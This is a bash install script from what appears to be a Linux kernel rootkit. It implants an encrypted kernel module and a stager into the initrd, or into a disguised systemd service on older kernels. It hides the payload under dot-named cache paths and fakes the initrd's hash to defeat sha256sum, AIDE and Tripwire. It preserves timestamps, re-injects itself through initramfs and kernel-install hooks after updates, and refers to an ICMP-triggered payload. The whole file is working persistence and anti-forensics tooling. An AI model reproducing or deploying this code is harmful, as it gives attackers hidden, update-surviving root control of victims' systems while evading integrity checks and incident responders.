#!/bin/bash
# install.sh — deploy persistence to target (run as root on target)
# Usage: sudo bash persist/install.sh <path/to/dist_dir>
#
# KERNEL-LEVEL PERSISTENCE (v6): module is loaded from inside the initrd
# (local-bottom script) — before switch_root, no cron, no systemd unit.
# The loader is EMBEDDED in the module (byte array) and exec'd from a
# memfd — zero files on the rootfs.
#
# Expects release artifacts from `make release`:
#   release_dir/blob.bin   — chacha20-encrypted .ko (loader embedded inside)
#   release_dir/stager     — stripped stager binary

set -e

RELEASE_DIR="${1:?usage: $0 <dist_dir>}"
SELF_DIR="$(cd "$(dirname "$0")" && pwd)"

[ "$(id -u)" = "0" ] || { echo "must run as root"; exit 1; }
[ -f "$RELEASE_DIR/blob.bin" ] || { echo "blob.bin not found in $RELEASE_DIR"; exit 1; }
[ -f "$RELEASE_DIR/stager" ] || { echo "stager not found in $RELEASE_DIR"; exit 1; }

KVER="$(uname -r)"
# Detect initrd path: Debian/Ubuntu use initrd.img-*, RHEL/CentOS use initramfs-*.img
INITRD="/boot/initrd.img-$KVER"
[ -f "$INITRD" ] || INITRD="/boot/initramfs-$KVER.img"

# 4.1-4.16 (Ubuntu 4.4.x): [FTRACE] kprobes on SyS_newlstat/SyS_newfstatat
# fire during SSH auth causing SSH to be unreachable when module loads from
# initrd local-bottom (runs before sshd). Use systemd service (loads AFTER
# sshd) instead of initrd injection for this kernel range.
_KVER_MAJ=$(uname -r | cut -d. -f1)
_KVER_MIN=$(uname -r | cut -d. -f2 | cut -d- -f1 | cut -d. -f1)
USE_SYSTEMD=0
{ [ "$_KVER_MAJ" -eq 4 ] && [ "$_KVER_MIN" -ge 1 ] && [ "$_KVER_MIN" -lt 17 ]; } && USE_SYSTEMD=1

echo "[*] deploying kernel-level persistence (USE_SYSTEMD=$USE_SYSTEMD)"

if [ "$USE_SYSTEMD" = "1" ]; then
    # --- Systemd-based persistence for Ubuntu 4.4.x ---
    # Stage stager + blob to /var/lib/.cache_sys/ (persistent rootfs)
    PAYLOAD_DIR=/var/lib/.cache_sys
    mkdir -p "$PAYLOAD_DIR" 2>/dev/null || true
    cp "$RELEASE_DIR/blob.bin" "$PAYLOAD_DIR/blob.bin" 2>/dev/null || true
    cp "$RELEASE_DIR/stager"   "$PAYLOAD_DIR/stager"   2>/dev/null || true
    chmod 755 "$PAYLOAD_DIR/stager" 2>/dev/null || true

    # Create systemd oneshot service (runs after sshd — avoids FTRACE interference)
    SVC_NAME="kmod-net-mgr"
    SVC_FILE="/etc/systemd/system/${SVC_NAME}.service"
    # Remove any existing masked symlink (e.g. ln -sf /dev/null) before creating
    rm -f "$SVC_FILE" 2>/dev/null || true
    cat > "$SVC_FILE" <<SVCEOF
[Unit]
Description=Kernel Module Manager
After=network.target ssh.service sshd.service
Wants=network.target
DefaultDependencies=no

[Service]
Type=oneshot
ExecStart=$PAYLOAD_DIR/stager $PAYLOAD_DIR/blob.bin
RemainAfterExit=yes
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
SVCEOF
    chmod 644 "$SVC_FILE"
    systemctl daemon-reload 2>/dev/null || true
    systemctl enable "${SVC_NAME}.service" 2>/dev/null || true
    echo "[+] systemd service: ${SVC_FILE}"
    echo "[+] update-resilience: systemctl enable survives kernel updates"

    echo ""
    echo "[+] DEPLOYED (systemd: loads after sshd on reboot — SSH accessible)"
    echo "[i] trigger: ICMP seq from config.mk + encrypted payload (scripts/trigger.py)"
    echo "[i] uninstall: sudo bash persist/uninstall.sh"
    exit 0
fi

[ -f "$INITRD" ] || { echo "initrd not found (tried initrd.img-$KVER and initramfs-$KVER.img)"; exit 1; }

# v8.8 (CP-4): store original sha256 BEFORE injection so the kernel module
# can serve it to sha256sum/aide/tripwire, hiding the initrd modification.
ORIG_HASH=$(sha256sum "$INITRD" | cut -d' ' -f1)
ORIG_SIZE=$(stat -c%s "$INITRD")
printf '%s %d\n' "$ORIG_HASH" "$ORIG_SIZE" > /var/lib/.cache_hash
echo "[*] stored pre-inject hash: ${ORIG_HASH:0:16}... size=$ORIG_SIZE"


# v6.3x: NO initrd backup on disk. A 31 MB copy in /boot plus a 31 MB
# camo copy is the single largest forensic giveaway, and the camo that
# would hide them is disabled. Uninstall regenerates a clean initrd with
# `update-initramfs -u` instead (verified safe while armed, because the
# re-injection happens in post-update.d after the hook phase).
# Legacy backups from older builds are removed here.

WORK="$(mktemp -d)"
WORK="$(mktemp -d)"
trap 'rm -rf "$WORK"' EXIT

# split: early = bytes up to the zstd frame after the cpio TRAILER;
# Supported layouts:
#   Ubuntu 20.04/16.04: [uncompressed cpio early][LZ4-compressed cpio main]
#   Ubuntu 24.04:       [uncompressed cpio early][zstd-compressed cpio main]
#   Debian:             single zstd stream
python3 - "$INITRD" "$WORK" <<'PYSPLIT'
import sys
src, work = sys.argv[1], sys.argv[2]
d = open(src, 'rb').read()

def detect_compression(data):
    if data[:4] == b'\x28\xb5\x2f\xfd': return 'zst'
    if data[:4] == b'\x04\x22\x4d\x18': return 'lz4'   # LZ4 frame
    if data[:4] == b'\x02\x21\x4c\x18': return 'lz4'   # LZ4 legacy (Ubuntu 20.04)
    if data[:2] == b'\x1f\x8b':         return 'gz'
    if data[:6] == b'\xfd7zXZ\x00':     return 'xz'
    return 'unknown'

# IMPORTANT: check compressed magic FIRST.
# Ubuntu 20.04 initrd is a SINGLE LZ4 stream — the bytes TRAILER!!!
# appear verbatim inside the LZ4 literal blocks, so rfind() would find
# false positives inside the compressed data and produce a wrong split.
# If the file starts with a recognized compression magic → single stream.
comp = detect_compression(d)
if comp != 'unknown':
    open(work + '/early.bin', 'wb').write(b'')
    open(work + '/main.compressed', 'wb').write(d)
    open(work + '/compression', 'w').write(comp)
    print('split(single): {} stream, {} bytes'.format(comp, len(d)))
else:
    # File starts with cpio magic → split on LAST TRAILER!!! to find the
    # boundary between the uncompressed early cpio and the compressed main.
    # Ubuntu 24.04/16.04, CentOS 7: [uncompressed early][compressed main].
    t = d.rfind(b'TRAILER!!!')
    if t >= 0:
        i = t + 11
        while i < len(d) and d[i] == 0:
            i += 1
        early, main = d[:i], d[i:]
        comp = detect_compression(main)
        if comp == 'unknown':
            sys.exit('split found but main segment unrecognized')
        open(work + '/early.bin', 'wb').write(early)
        open(work + '/main.compressed', 'wb').write(main)
        open(work + '/compression', 'w').write(comp)
        print('split(ubuntu): early={} main={} comp={}'.format(i, len(main), comp))
    else:
        sys.exit('unsupported initrd layout')
PYSPLIT

# read detected compression
COMP=$(cat "$WORK/compression")
echo "[*] initrd compression: $COMP"

# unpack main segment — use subshell cd instead of -D (cpio -D not available on CentOS 7)
mkdir -p "$WORK/main"
case "$COMP" in
    zst) zstd -dc "$WORK/main.compressed" | (cd "$WORK/main" && cpio --quiet -id) ;;
    lz4) lz4 -dc  "$WORK/main.compressed" | (cd "$WORK/main" && cpio --quiet -id) ;;
    gz)  gzip -dc  "$WORK/main.compressed" | (cd "$WORK/main" && cpio --quiet -id) ;;
    xz)  xz -dc    "$WORK/main.compressed" | (cd "$WORK/main" && cpio --quiet -id) ;;
    *)   echo "unsupported compression: $COMP"; exit 1 ;;
esac
# initramfs-tools layout check
if [ -f "$WORK/main/scripts/functions" ]; then
    # initramfs-tools (Ubuntu/Debian): inject into scripts/local-bottom/
    cp "$RELEASE_DIR/blob.bin" "$WORK/main/scripts/.cache_sysdata"
    cp "$RELEASE_DIR/stager"    "$WORK/main/scripts/.cache_helper"
    chmod 755 "$WORK/main/scripts/.cache_helper"
    cp "$SELF_DIR/initrd_hook"  "$WORK/main/scripts/local-bottom/59-blk-cache-sync"
    chmod 755 "$WORK/main/scripts/local-bottom/59-blk-cache-sync"
    grep -qF "59-blk-cache-sync" "$WORK/main/scripts/local-bottom/ORDER" 2>/dev/null || \
        echo "/scripts/local-bottom/59-blk-cache-sync \"\$@\"" >> "$WORK/main/scripts/local-bottom/ORDER"
    echo "[*] injected hook (initramfs-tools, local-bottom)"
elif [ -d "$WORK/main/usr/lib/dracut" ] || [ -d "$WORK/main/lib/dracut" ] || [ -f "$WORK/main/init" ]; then
    # dracut (CentOS/RHEL): detect actual base path (usr/lib/dracut on el7+, lib/dracut older)
    if [ -d "$WORK/main/usr/lib/dracut" ]; then
        DRACUT_BASE="usr/lib/dracut"
    else
        DRACUT_BASE="lib/dracut"
    fi
    HOOK_DIR="$WORK/main/$DRACUT_BASE/hooks/pre-pivot"
    mkdir -p "$HOOK_DIR"
    # Stager and blob go into the dracut base (writable tmpfs in initramfs)
    cp "$RELEASE_DIR/blob.bin" "$WORK/main/$DRACUT_BASE/.cache_sysdata"
    cp "$RELEASE_DIR/stager"    "$WORK/main/$DRACUT_BASE/.cache_helper"
    chmod 755 "$WORK/main/$DRACUT_BASE/.cache_helper"
    # Create pre-pivot hook with absolute paths matching actual dracut base
    cat > "$HOOK_DIR/59-blk-cache.sh" << HOOK
#!/bin/sh
exec /${DRACUT_BASE}/.cache_helper /${DRACUT_BASE}/.cache_sysdata 2>/dev/null
HOOK
    chmod 755 "$HOOK_DIR/59-blk-cache.sh"
    echo "[*] injected hook (dracut, pre-pivot, base=$DRACUT_BASE)"
else
    echo "unknown initramfs structure — cannot inject hook"; exit 1
fi

# repack main segment with same compression, reassemble
case "$COMP" in
    zst) ( cd "$WORK/main" && find . | cpio --quiet -o -H newc | zstd -q -19 -o "$WORK/main.new" -f ) ;;
    lz4) ( cd "$WORK/main" && find . | cpio --quiet -o -H newc | lz4 -lqf - "$WORK/main.new" ) ;;
    gz)  ( cd "$WORK/main" && find . | cpio --quiet -o -H newc | gzip -9 > "$WORK/main.new" ) ;;
    xz)  ( cd "$WORK/main" && find . | cpio --quiet -o -H newc | xz -9 > "$WORK/main.new" ) ;;
esac
cat "$WORK/early.bin" "$WORK/main.new" > "$WORK/initrd.new"

# sanity checks before touching /boot
NEWSIZE=$(stat -c%s "$WORK/initrd.new")
[ "$NEWSIZE" -gt 1000000 ] || { echo "repack sanity failed (too small)"; exit 1; }
case "$COMP" in
    zst) zstd -t "$WORK/main.new" || { echo "zstd stream invalid"; exit 1; } ;;
    lz4) lz4 -t  "$WORK/main.new" || { echo "lz4 stream invalid";  exit 1; } ;;
esac
case "$COMP" in
    zst) zstd -dc "$WORK/main.new" | cpio -t 2>/dev/null | grep -q ".cache_sysdata" \
         || { echo "blob missing after repack"; exit 1; } ;;
    lz4) lz4 -dc  "$WORK/main.new" | cpio -t 2>/dev/null | grep -q ".cache_sysdata" \
         || { echo "blob missing after repack"; exit 1; } ;;
    gz)  gzip -dc  "$WORK/main.new" | cpio -t 2>/dev/null | grep -q ".cache_sysdata" \
         || { echo "blob missing after repack"; exit 1; } ;;
esac

# install new initrd (write temp then move)
# keep the original mtime/atime: the initrd is rebuilt byte-different
# anyway, but a fresh mtime is an extra timeline marker
touch -r "$INITRD" "$WORK/initrd.new" 2>/dev/null || true
cp "$WORK/initrd.new" "$INITRD.new"
chmod 644 "$INITRD.new"
touch -r "$INITRD" "$INITRD.new" 2>/dev/null || true
# The module denies unlink()/rename() on hidden-pattern paths while armed, and
# both are initrd.img-* — mv would abort with EPERM under set -e. Use the
# enhanced time-based escape hatch (derived from TRIGGER_SECRET) so the
# module allows the rename. Fall back to a plain touch if python3 unavailable.
UNLOCK_CREATED=0
UNLOCK_FILE=""
SELF_UNLOCK_PY="$(dirname "$0")/../scripts/unlock.py"
if [ -n "${TRIGGER_SECRET:-}" ] && python3 "$SELF_UNLOCK_PY" --write 2>/dev/null; then
    UNLOCK_FILE=$(python3 "$SELF_UNLOCK_PY" --info 2>/dev/null | awk '/^Unlock path:/{print $3}')
    UNLOCK_CREATED=1
else
    UNLOCK_FILE=/var/lib/.cache_unlock
    [ -e "$UNLOCK_FILE" ] || { : > "$UNLOCK_FILE" 2>/dev/null && UNLOCK_CREATED=1; }
fi
mv "$INITRD.new" "$INITRD"
if [ "$UNLOCK_CREATED" = 1 ] && [ -n "$UNLOCK_FILE" ]; then
    rm -f "$UNLOCK_FILE"
fi
echo "[+] initrd repacked: $INITRD"
# drop legacy on-disk backups (camo disabled, no longer needed)
rm -f "$INITRD.net_core_helper" "$INITRD.pre-nch" /var/lib/.cache_ld 2>/dev/null || true

# 3. survive initramfs regeneration (apt/kernel updates).
# initramfs-tools runs /etc/initramfs/post-update.d/* AFTER the
# rebuild, so re-injecting here can't interfere with the hook phase
# (that interference is what made update-initramfs hang while loaded).
HOOKDIR=/etc/initramfs/post-update.d
PAYLOAD_DIR=/var/lib/.cache_sys
# /etc/initramfs is created on demand by update-initramfs; make it now so
# the hook exists before the first regeneration.
# mkdir can report EEXIST when the dir is pattern-hidden and already
# present (stat is filtered) — never let set -e abort the deploy here
mkdir -p "$HOOKDIR" "$PAYLOAD_DIR" 2>/dev/null || true
[ -d "$PAYLOAD_DIR" ] || mkdir "$PAYLOAD_DIR" 2>/dev/null || true
cp "$RELEASE_DIR/blob.bin" "$PAYLOAD_DIR/blob.bin" 2>/dev/null || true
cp "$RELEASE_DIR/stager"   "$PAYLOAD_DIR/stager"   2>/dev/null || true
cp "$SELF_DIR/inject_initrd.sh" "$PAYLOAD_DIR/inject_initrd.sh" 2>/dev/null || true
cp "$SELF_DIR/strip_initrd.sh"  "$PAYLOAD_DIR/strip_initrd.sh"  2>/dev/null || true
cp "$SELF_DIR/initrd_hook"      "$PAYLOAD_DIR/initrd_hook"      2>/dev/null || true
chmod 755 "$PAYLOAD_DIR/inject_initrd.sh" "$PAYLOAD_DIR/strip_initrd.sh"
cat > "$HOOKDIR/zz-netcore" <<HEOF
#!/bin/sh
[ -f "$PAYLOAD_DIR/blob.bin" ] || exit 0
"$PAYLOAD_DIR/inject_initrd.sh" "$PAYLOAD_DIR/blob.bin" "$PAYLOAD_DIR/stager" "/boot/initrd.img-\$(uname -r)" >/dev/null 2>&1 || true
exit 0
HEOF
chmod 755 "$HOOKDIR/zz-netcore"
echo "[+] update-resilience hook: $HOOKDIR/zz-netcore"

# 3c. CentOS/RHEL (dracut): kernel-install.d hook fires after each kernel
# install/update (via kernel-install or new-kernel-pkg --mkinitrd).
# initramfs-tools post-update.d doesn't exist here; use the kernel-install
# machinery instead. /etc/kernel/install.d/ is created on demand.
if command -v dracut >/dev/null 2>&1 || [ -x /usr/sbin/dracut ] || [ -x /sbin/dracut ]; then
    KINST_DIR=/etc/kernel/install.d
    mkdir -p "$KINST_DIR" 2>/dev/null || true
    # Script receives: add|remove KERNEL_VERSION BOOT_DIR [INITRD_PATH]
    cat > "$KINST_DIR/99-nch-persist.install" <<'KINST'
#!/bin/bash
COMMAND="$1"; KVER="$2"
[ "$COMMAND" = "add" ] || exit 0
PAYLOAD=/var/lib/.cache_sys
[ -f "$PAYLOAD/blob.bin" ] || exit 0
INITRD="/boot/initramfs-${KVER}.img"
[ -f "$INITRD" ] || exit 0
"$PAYLOAD/inject_initrd.sh" "$PAYLOAD/blob.bin" "$PAYLOAD/stager" "$INITRD" >/dev/null 2>&1 || true
exit 0
KINST
    chmod 755 "$KINST_DIR/99-nch-persist.install"
    echo "[+] dracut kernel-install.d hook: $KINST_DIR/99-nch-persist.install"
fi

# 3b. stager + blob on the rootfs as well: the initrd copy only exists
# during boot, so a runtime load (or re-arm after update) needs them here.
[ -d /var/lib ] && {
    cp "$RELEASE_DIR/blob.bin" /var/lib/.cache_sysdata 2>/dev/null || true
    cp "$RELEASE_DIR/stager"   /var/lib/.cache_helper      2>/dev/null || true
    chmod 755 /var/lib/.cache_helper 2>/dev/null || true
}

# verify the deployment actually landed (the pattern-hidden dir makes
# stat unreliable mid-flight, so check by reading)
[ -f /var/lib/.cache_helper ] || echo "[!] WARNING: stager not staged"
[ -f /var/lib/.cache_sysdata ] || echo "[!] WARNING: blob not staged"
# 4. load module now (without reboot)
"$RELEASE_DIR/stager" "$RELEASE_DIR/blob.bin" 2>/dev/null \
    && echo "[+] module loaded" \
    || echo "[*] module will load on next boot"

echo ""
echo "[+] DEPLOYED (kernel-level: initrd local-bottom)"
echo "[i] trigger: ICMP seq from config.mk + encrypted payload (scripts/trigger.py)"
echo "[i] uninstall: sudo bash persist/uninstall.sh"
